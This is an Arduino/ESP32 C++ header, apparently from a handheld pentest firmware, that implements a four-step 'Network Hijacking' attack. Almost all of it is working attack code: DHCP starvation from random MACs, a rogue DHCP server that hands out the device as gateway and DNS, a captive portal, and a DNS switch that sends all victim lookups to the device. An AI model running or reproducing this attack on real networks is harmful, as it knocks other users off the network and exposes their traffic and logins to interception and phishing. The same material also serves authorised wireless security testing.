#pragma once
// Network Hijacking - faithful port of V1 DHCPAttackAuto(): a four-step combo.
// V1 opens with confirmPopup("Some explanation ?"). Answer Y -> each step shows
// its explanatory screen and waits for Enter; answer N -> all four steps run
// back-to-back automatically with no explain screens and no Enter waits.
// Step 1 starves the real DHCP pool (DISCOVER/REQUEST flood from random MACs
// until a run of NAKs); Step 2 runs a rogue DHCP server for ~15s that answers
// every DISCOVER/REQUEST with our IP as gateway + DNS; Step 3 brings up the
// captive portal (web server + DNS) exactly like V1 createCaptivePortal(); Step 4
// flips the shared captive DNS onto our STA IP (V1 switchDNS()) so the poisoned
// clients resolve everything to us, then keeps pumping the live portal until Back.
// Reuses the dhcp_starve, rogue_dhcp and captive_portal engines. Requires an
// active STA connection. Device-agnostic.
//
// Resident-model note: V1 let the global main loop keep servicing the portal
// after DHCPAttackAuto() returned. V2 runs one module at a time, so Step 4 does
// not return to the menu; it stays resident and pumps g_dns/g_srv so the portal
// and the switched DNS actually redirect clients. Back tears it all down.
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/layout.h"
#include "../../core/storage.h"       // storage().cfgStr for the reconnect creds
#include "dhcp_starve.h"              // dstarve:: helpers
#include "rogue_dhcp.h"              // rdhcp:: helpers
#include "../portal/captive_portal.h" // portal_run_detail:: shared portal + switchDns

namespace evil {

class NetHijackModule : public Module {
 public:
  const char* name() const override { return "Network Hijacking"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 20; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    if (WiFi.localIP() == IPAddress(0,0,0,0)) { notconn_ = true; return true; }
    phase_ = CONFIRM; discover_ = offer_ = request_ = ack_ = nak_ = 0; it_ = 0; pct_ = 0;
    totalIPs_ = dstarve::calcTotalIPs(WiFi.subnetMask());
    if (totalIPs_ == 0) totalIPs_ = 255;   // V1 fallback when the mask yields zero
    randomSeed(esp_random());
    drawConfirm(ctx);    // V1: confirmPopup("Some explanation ?")
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace dstarve;
    if (notconn_) { banner(ctx, "Not connected..."); if (ctx.nav != Nav::NONE) return Tick::DONE; return Tick::CONTINUE; }
    if (ctx.nav == Nav::BACK && phase_ != CONFIRM) return Tick::DONE;

    if (phase_ == CONFIRM) {   // V1 confirmPopup: Y -> explain path, N -> auto path
      if (ctx.key == 'y') { explain_ = true;  explainStep1(ctx); phase_ = INTRO1; }
      else if (ctx.key == 'n') { explain_ = false; startStarve(ctx); }
      else if (ctx.nav == Nav::BACK) return Tick::DONE;
      return Tick::CONTINUE;
    }

    if (phase_ == INTRO1) {   // explain path: wait Enter to start starvation (V1)
      if (ctx.nav == Nav::SELECT) startStarve(ctx);
      return Tick::CONTINUE;
    }
    if (phase_ == INTRO2) {   // explain path: wait Enter to start the rogue phase (V1)
      if (ctx.nav == Nav::SELECT) startRogue(ctx);
      return Tick::CONTINUE;
    }
    if (phase_ == INTRO3) {   // explain path: wait Enter to start the captive portal (V1)
      if (ctx.nav == Nav::SELECT) startPortal(ctx);
      return Tick::CONTINUE;
    }
    if (phase_ == INTRO4) {   // explain path: wait Enter to switch DNS onto us (V1)
      if (ctx.nav == Nav::SELECT) doSwitchDns(ctx);
      return Tick::CONTINUE;
    }

    if (phase_ == DETECT) {   // V1 detectDHCPServer(): probe, learn server from first OFFER
      if (ctx.nav == Nav::SELECT) {   // V1: Press ENTER to cancel
        serverIP_ = WiFi.gatewayIP(); detected_ = false; beginStarve(ctx); return Tick::CONTINUE;
      }
      uint8_t mac[6]; randomMac(mac, it_++);
      uint8_t pkt[300]; int n = buildDhcp(pkt, mac, 1, IPAddress(), IPAddress());
      udpBroadcast(pkt, n);   // #47: checked beginPacket/write/endPacket (unchecked could silently never leave)
      uint32_t t0 = millis();
      while (millis() - t0 < 400) {
        int rn = s_udp.parsePacket();
        if (rn > 0 && rn <= 512) { uint8_t rb[512]; s_udp.read(rb, rn);
          if (mtype(rb, rn) == 2) {
            IPAddress s(rb[20], rb[21], rb[22], rb[23]);      // V1: siaddr, 0.0.0.0 -> gateway
            if (s == IPAddress(0,0,0,0)) s = WiFi.gatewayIP();
            serverIP_ = s; detected_ = true; beginStarve(ctx); return Tick::CONTINUE;
          } }
        delay(2);
      }
      if (millis() - detectStart_ >= 16000) { serverIP_ = WiFi.gatewayIP(); detected_ = false; beginStarve(ctx); }
      return Tick::CONTINUE;
    }

    if (phase_ == STARVE) {
      // V1 startDHCPStarvation loop: one full DISCOVER/OFFER/REQUEST/ACK transaction,
      // live counters, until 50 NAKs (success) or the user presses Enter.
      bool userStop = (ctx.nav == Nav::SELECT);
      if (!userStop) {
        uint8_t mac[6]; randomMac(mac, it_++);
        uint8_t pkt[300]; int n = buildDhcp(pkt, mac, 1, IPAddress(), IPAddress());
        udpBroadcast(pkt, n);   // #47: checked send (unchecked beginPacket could silently never leave)
        discover_++;
        uint32_t t0 = millis(); IPAddress off, srv; bool gotOffer = false;
        while (millis() - t0 < 3000) {   // V1: wait up to 3000ms for OFFER/NAK
          int rn = s_udp.parsePacket();
          if (rn > 0 && rn <= 512) { uint8_t rb[512]; s_udp.read(rb,rn); uint8_t mt = mtype(rb,rn);
            if (mt == 6) { nak_++; break; }
            if (mt == 2) { offer_++; off = IPAddress(rb[16],rb[17],rb[18],rb[19]); lastIP_ = off; srv = srvId(rb,rn); gotOffer = true; break; } } }
        if (gotOffer) {
          n = buildDhcp(pkt, mac, 3, off, srv); udpBroadcast(pkt, n);   // #47: checked send
          request_++;
          t0 = millis();
          while (millis()-t0 < 3000) {   // V1: wait up to 3000ms for ACK/NAK
            int rn = s_udp.parsePacket();
            if (rn>0&&rn<=512){ uint8_t rb[512]; s_udp.read(rb,rn); uint8_t mt=mtype(rb,rn);
              if(mt==5){ ack_++; lastIP_ = off; break; } if(mt==6){ nak_++; break; } } }
        }
        pct_ = totalIPs_ ? (int)((float)ack_ / (float)totalIPs_ * 100.0f) : 0;
        drawStarveStats(ctx);
      }
      if (nak_ >= dstarve::NAK_GOAL || userStop) {
        if (userStop) { Display& d = ctx.display; d.setText(color::White,color::Black,lay::body(d)); d.text(lay::px(d,5), d.height()-lay::px(d,14), "Attack stopped"); d.flush(); delay(1000); }
        if (nak_ >= dstarve::NAK_GOAL) { drawSuccess(ctx); delay(4000); }   // V1 success screen
        drawTotals(ctx); delay(4000);                                       // V1 totals screen
        dstarve::s_udp.stop();
        if (explain_) { explainStep2(ctx); phase_ = INTRO2; } else startRogue(ctx);
      }
      return Tick::CONTINUE;
    }

    if (phase_ == ROGUE) {
      // V1 rogueDHCPAuto: ~15s, answer with poisoned config, rolling log; then portal.
      using namespace rdhcp;
      if (millis() - rogueStart_ > 15000) { r_udp.stop(); updateRogueLog(ctx, "Rogue DHCP stopped.");
        if (explain_) { explainStep3(ctx); phase_ = INTRO3; } else startPortal(ctx); return Tick::CONTINUE; }
      int n = r_udp.parsePacket();
      if (n > 0 && n <= 512) { uint8_t buf[512]; r_udp.read(buf,n); uint8_t mt = dhcpMsgType(buf,n), suf = 0;
        updateRogueLog(ctx, "Packet received");
        if (mt == 1) { updateRogueLog(ctx, "Discover. Preparing Offer..."); int sz = prepareResponse(buf,n,2,suf); if (sz) rsend(buf,sz); updateRogueLog(ctx, "Offer sent."); }
        else if (mt == 3) { updateRogueLog(ctx, "Request. Preparing ACK..."); int sz = prepareResponse(buf,n,5,suf); if (sz) rsend(buf,sz); updateRogueLog(ctx, "ACK sent."); } }
      return Tick::CONTINUE;
    }

    // PORTAL phase: keep the live portal + switched DNS running (V2 resident model)
    portal_run_detail::pumpPortal();
    uint32_t now = millis();
    if (now - lastDraw_ >= 400) { lastDraw_ = now;
      Display& d = ctx.display; d.clear(color::Black);
      d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d,6), lay::px(d,6), "Net Hijack");
      d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d,5), lay::px(d,28), "DNS reset, new IP:");
      d.setText(color::White, color::Black, lay::body(d));
      d.text(lay::px(d,5), lay::px(d,50), dnsIP_.toString().c_str());
      char l[40]; snprintf(l, sizeof l, "Clients: %d", WiFi.softAPgetStationNum()); d.text(lay::px(d,5), lay::px(d,64), l);
      d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d,5), d.height() - lay::px(d,17), "` to stop");
      d.flush();
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override { (void)ctx; dstarve::s_udp.stop(); rdhcp::r_udp.stop();
    portal_run_detail::stopPortalShared();
    if (staticMode_) {   // #47: undo the static-IP pin -> back to a normal DHCP link on the SAME AP
      WiFi.config(IPAddress((uint32_t)0), IPAddress((uint32_t)0), IPAddress((uint32_t)0));  // 0.0.0.0 = re-enable DHCP client
      WiFi.disconnect(false, false); delay(100);   // KEEP current creds (match dhcp_starve exit)
      WiFi.begin();                                // reconnect to the SAME current AP with DHCP
      staticMode_ = false;
    }
    radio().release(); }

 private:
  enum Phase { CONFIRM, INTRO1, DETECT, STARVE, INTRO2, ROGUE, INTRO3, INTRO4, PORTAL };
  Phase phase_ = CONFIRM;
  bool notconn_ = false, explain_ = true, detected_ = false, staticMode_ = false;
  uint32_t discover_=0, offer_=0, request_=0, ack_=0, nak_=0; uint16_t it_=0;
  uint32_t rogueStart_=0, detectStart_=0, lastDraw_=0;
  int pct_=0; uint32_t totalIPs_=0;
  IPAddress dnsIP_, serverIP_, lastIP_;
  String rlog_[10]; int rlogIdx_=0;   // V1 displayLinesRogue rolling log (maxLinesRogue=10)

  static uint8_t mtype(const uint8_t* p,int n){int i=240;while(i<n){uint8_t t=p[i++];if(t==255)break;if(t==0)continue;if(i>=n)break;uint8_t l=p[i++];if(i+l>n)break;if(t==53&&l==1)return p[i];i+=l;}return 0;}
  static IPAddress srvId(const uint8_t* p,int n){int i=240;while(i<n){uint8_t t=p[i++];if(t==255)break;if(t==0)continue;if(i>=n)break;uint8_t l=p[i++];if(i+l>n)break;if(t==54&&l==4)return IPAddress(p[i],p[i+1],p[i+2],p[i+3]);i+=l;}return IPAddress();}
  void rsend(uint8_t* p,int n){rdhcp::r_udp.beginPacket(IPAddress(255,255,255,255),68);rdhcp::r_udp.write(p,n);rdhcp::r_udp.endPacket();}

  // ---- V1 static-IP pin pre-flow (ino:19512-19601), run once before we usurp the
  // DHCP role. V1 startDHCPStarvation() calls saveCurrentNetworkConfig ->
  // disconnectWiFi -> configureStaticIP -> reconnectWiFi: snapshot our current
  // lease, drop the STA link, pin IP/gateway/subnet/DNS with WiFi.config(), then
  // rejoin from the stored creds so the box keeps a stable identity on the LAN
  // while the rogue DHCP hands out poisoned leases. Reads the same keys
  // (wifi_ssid/wifi_pass) the kernel/RadioArbiter reconnect the STA with; an empty
  // password means an open network (V1 getWifiSecurity == "Open"). V1 spins
  // forever on reconnect; bounded here (20s) so a failed rejoin cannot hang the
  // kernel (same static IP + saved creds on the same AP normally rejoin within a
  // second or two, after which the attack proceeds over broadcast UDP regardless
  // of link state). Guard: no-op if the STA is not up (enter() already bailed
  // "Not connected..." in that case).
  void pinStaticIP(Context& ctx) {
    if (WiFi.status() != WL_CONNECTED || WiFi.localIP() == IPAddress(0,0,0,0)) return;
    Display& d = ctx.display;

    // saveCurrentNetworkConfig(): snapshot + "Current network saved:" 2s (ino:19512).
    IPAddress ip = WiFi.localIP(), gw = WiFi.gatewayIP(),
              mask = WiFi.subnetMask(), dns = WiFi.dnsIP();
    String ss = WiFi.SSID();   // #47: the network we are actually on now (not storage()'s stale saved net)
    d.clear(color::Black); d.setText(color::White, color::Black, lay::body(d));
    char l[44]; int y = lay::px(d,5);
    d.text(lay::px(d,5), y, "Current network saved:");                              y += d.fontHeight() + lay::px(d,4);
    snprintf(l, sizeof l, "IP: %s",      ip.toString().c_str());   d.text(lay::px(d,5), y, l); y += d.fontHeight() + lay::px(d,4);
    snprintf(l, sizeof l, "Subnet: %s",  mask.toString().c_str()); d.text(lay::px(d,5), y, l); y += d.fontHeight() + lay::px(d,4);
    snprintf(l, sizeof l, "Gateway: %s", gw.toString().c_str());   d.text(lay::px(d,5), y, l); y += d.fontHeight() + lay::px(d,4);
    snprintf(l, sizeof l, "DNS: %s",     dns.toString().c_str());  d.text(lay::px(d,5), y, l);
    d.flush(); delay(2000);

    // disconnectWiFi(): drop STA, "WiFi disconnected." 1s (ino:19542).
    // #47: disconnect(false,false) KEEPS the driver's live creds so WiFi.begin() re-associates with
    // the SAME AP we are on now (disconnect(true) wiped them and forced a stale-saved-creds rejoin).
    WiFi.disconnect(false, false);
    pinStatus(ctx, "WiFi disconnected.", nullptr); delay(1000);

    // configureStaticIP(): pin IP/gw/subnet/dns, success/fail screen (ino:19554).
    if (!WiFi.config(ip, gw, mask, dns)) { pinStatus(ctx, "Failed to configure", " static IP."); delay(2000); }
    else                                 { staticMode_ = true; pinStatus(ctx, "Static IP configured ", "successfully."); delay(1000); }

    // reconnectWiFi(): rejoin the CURRENT AP, dots, "Connected to WiFi." 1s (ino:19574).
    // #47 "c'est toujours le PREMIER reseau qui est vise": WiFi.begin() (no args) re-associates with
    // the retained live creds (the network we are on now). storage() wifi_ssid/wifi_pass is only a
    // fallback, and only when it matches the CURRENT SSID, so the attack never switches networks.
    WiFi.begin();
    String dots; uint32_t t0 = millis();
    while (WiFi.status() != WL_CONNECTED && millis() - t0 < 20000) {
      delay(500); dots += ".";
      pinStatus(ctx, "Reconnecting to WiFi...", dots.c_str());
    }
    if (WiFi.status() != WL_CONNECTED && ss.length()) {   // fallback: stored creds ONLY if they match the current net
      String pass = (storage().cfgStr("wifi_ssid", "") == ss) ? storage().cfgStr("wifi_pass", "") : String("");
      if (pass.length()) WiFi.begin(ss.c_str(), pass.c_str());
      else               WiFi.begin(ss.c_str());
      t0 = millis();
      while (WiFi.status() != WL_CONNECTED && millis() - t0 < 10000) {
        delay(500); dots += ".";
        pinStatus(ctx, "Reconnecting to WiFi...", dots.c_str());
      }
    }
    pinStatus3(ctx, "Reconnecting to WiFi...", dots.c_str(), "Connected to WiFi.");
    delay(1000);
  }
  // V1 pin-flow status screens (V1 menuTextUnFocused body text -> White on Black here,
  // matching this module's other status/title screens).
  void pinStatus(Context& ctx, const char* l0, const char* l1) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d,5), lay::px(d,5), l0); if (l1) d.text(lay::px(d,5), lay::px(d,22), l1); d.flush();
  }
  void pinStatus3(Context& ctx, const char* l0, const char* l1, const char* l2) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d,5), lay::px(d,5), l0); d.text(lay::px(d,5), lay::px(d,22), l1); d.text(lay::px(d,5), lay::px(d,39), l2); d.flush();
  }

  // ---- Step transitions (mirror V1 DHCPAttackAuto's call sequence) ----
  void startStarve(Context& ctx) {   // V1 startDHCPStarvation() entry: pin IP, open :68, detect server
    pinStaticIP(ctx);                // V1 save/disconnect/static/reconnect pre-flow (ino:19705-19707)
    dstarve::s_udp.begin(68);
    detectStart_ = millis();
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d,5), lay::px(d,5), d.width() < 240 ? "Detecting DHCP..." : "Detecting DHCP server...");   // AWOK Mini: shorten so it fits 128px
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d,5), lay::px(d,30), "Press ENTER to cancel");
    d.flush();
    phase_ = DETECT;
  }
  void beginStarve(Context& ctx) {   // after detection: show server screen, start flooding
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d,5), lay::px(d,5), "Starvation running on:");
    d.setText(color::White, color::Black, lay::body(d));
    if (detected_) { char l[40]; snprintf(l, sizeof l, "DHCP server: %s", serverIP_.toString().c_str()); d.text(lay::px(d,5), lay::px(d,26), l); }
    else d.text(lay::px(d,5), lay::px(d,26), "Unknow DHCP server");
    d.flush();
    phase_ = STARVE;
  }
  void startRogue(Context& ctx) {   // V1 rogueDHCPAuto() entry
    using namespace rdhcp;
    dstarve::s_udp.stop();
    r_ip = WiFi.localIP(); r_subnet = WiFi.subnetMask(); r_dns = WiFi.localIP();
    initClients();
    r_udp.begin(67);
    rogueStart_ = millis();
    for (int i = 0; i < 10; i++) rlog_[i] = ""; rlogIdx_ = 0;
    updateRogueLog(ctx, "DHCP running...");   // V1 updateDisplay("DHCP running...")
    phase_ = ROGUE;
  }
  void startPortal(Context& ctx) {   // V1 createCaptivePortal()
    portal_run_detail::startPortalShared();
    if (explain_) { explainStep4(ctx); phase_ = INTRO4; } else doSwitchDns(ctx);
  }
  void doSwitchDns(Context& ctx) {   // V1 switchDNS()
    (void)ctx;
    dnsIP_ = portal_run_detail::switchDns();
    lastDraw_ = 0; phase_ = PORTAL;
  }

  // ---- Screens ----
  // V1 confirmPopup: size 1.5, message centered, green Y at (60,110), red N at (width-60,110).
  void drawConfirm(Context& ctx) {
    Display& d = ctx.display; d.clear(color::Black);
    const char* msg = "Some explanation ?";
    int messageWidth = (int)strlen(msg) * lay::px(d,9);   // V1: each char ~9px at size 1.5
    int startX = (d.width() - messageWidth) / 2;
    d.setText(color::White, color::Black, lay::title(d)); d.text(startX, d.height() / 2, msg);
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d,60), d.height() - lay::px(d,25), "Y");
    d.setText(color::Red,   color::Black, lay::title(d)); d.text(d.width() - lay::px(d,60), d.height() - lay::px(d,25), "N");
    d.flush();
  }

  // V1 live-stats block: fillRect(0,40,width,...) then counters at y=40 step 12.
  void drawStarveStats(Context& ctx) {
    Display& d = ctx.display; d.fillRect(0, lay::px(d,40), d.width(), lay::px(d,90), color::Black);
    d.setText(color::White, color::Black, lay::body(d));
    char l[44]; int y = lay::px(d,40);
    snprintf(l,sizeof l,"Pool percentage: %d%%", pct_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Send Discover: %lu",(unsigned long)discover_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Received Offer: %lu",(unsigned long)offer_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Send Request: %lu",(unsigned long)request_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Received ACK: %lu",(unsigned long)ack_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Received NAK: %lu",(unsigned long)nak_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Last IP:%s", lastIP_.toString().c_str()); d.text(lay::px(d,5),y,l);
    d.flush();
  }
  // V1 success screen (shown only when NAK goal reached), delay 4000 by the caller.
  void drawSuccess(Context& ctx) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::body(d));
    d.text(lay::px(d,5), lay::px(d,30), "DHCP Starvation Stopped.");
    d.text(lay::px(d,5), lay::px(d,54), "The number of NAK suggest");
    d.text(lay::px(d,5), lay::px(d,66), "a successfull DHCP");
    d.text(lay::px(d,5), lay::px(d,78), "Starvation !!!");
    d.flush();
  }
  // V1 final totals summary, delay 4000 by the caller.
  void drawTotals(Context& ctx) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::body(d));
    char l[44]; int y = lay::px(d,30);
    d.text(lay::px(d,5), y, "DHCP Starvation Stopped."); y += d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Pool percentage: %d%%", pct_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total Discover: %lu",(unsigned long)discover_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total Offer: %lu",(unsigned long)offer_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total Request: %lu",(unsigned long)request_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total ACK: %lu",(unsigned long)ack_); d.text(lay::px(d,5),y,l); y+=d.fontHeight() + lay::px(d,4);
    snprintf(l,sizeof l,"Total NAK: %lu",(unsigned long)nak_); d.text(lay::px(d,5),y,l);
    d.flush();
  }
  // V1 updateDisplay(): push to the 10-line rolling buffer, redraw newest-first at y=10 step 12.
  void updateRogueLog(Context& ctx, const char* msg) {
    rlog_[rlogIdx_] = msg; rlogIdx_ = (rlogIdx_ + 1) % 10;
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::body(d));
    int y = lay::px(d,10);
    for (int i = 0; i < 10; i++) { int idx = (rlogIdx_ - i - 1 + 10) % 10;
      if (rlog_[idx].length()) { d.text(lay::px(d,5), y, rlog_[idx].c_str()); y += d.fontHeight() + lay::px(d,4); } }
    d.flush();
  }

  void banner(Context& ctx, const char* s) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d,6), lay::px(d,6), "Net Hijack");
    d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d,5), lay::px(d,28), s);
    d.setText(color::DarkGray, color::Black, lay::body(d)); d.text(lay::px(d,5), d.height() - lay::px(d,17), "` to stop");
    d.flush();
  }

  // V1 DHCPAttackAuto explanatory screens (verbatim text) + "Press Enter to start".
  void explain(Context& ctx, const char* title, const char* const* lines, int n) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    int y = lay::px(d,6); d.text(lay::px(d,5), y, title); y += d.fontHeight() + lay::px(d,6);
    for (int i = 0; i < n; ++i) { d.text(lay::px(d,5), y, lines[i]); y += d.fontHeight() + lay::px(d,5); }
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d,5), y + lay::px(d,2), "Press Enter to start");
    d.flush();
  }
  void explainStep1(Context& ctx) {
    static const char* const L[] = { "Send multiple fake new", "client to saturate the",
      "the pool of available", "IP address that DHCP can", "provide. NAK = Starvation" };
    explain(ctx, "Step 1 : DHCP Starvation.", L, 5);
  }
  void explainStep2(Context& ctx) {
    static const char* const L[] = { "The Original DHCP cant", "provide new IP so we",
      "now answering any DHCP", "request with hijacked", "DNS that at evil IP." };
    explain(ctx, "Step 2 : Rogue DHCP.", L, 5);
  }
  void explainStep3(Context& ctx) {
    static const char* const L[] = { "Start the Web server", "with DNS Spoofing.",
      "Start the portal to", "provide page and DNS.", "DNS spoof any request." };
    explain(ctx, "Step 3 : Start Web.", L, 5);
  }
  void explainStep4(Context& ctx) {
    static const char* const L[] = { "Changing DNS IP with", "local IP address to",
      "provide Spoofed DNS", "query to the clients." };
    explain(ctx, "Step 4 : Change DNS IP.", L, 4);
  }
};

}  // namespace evil
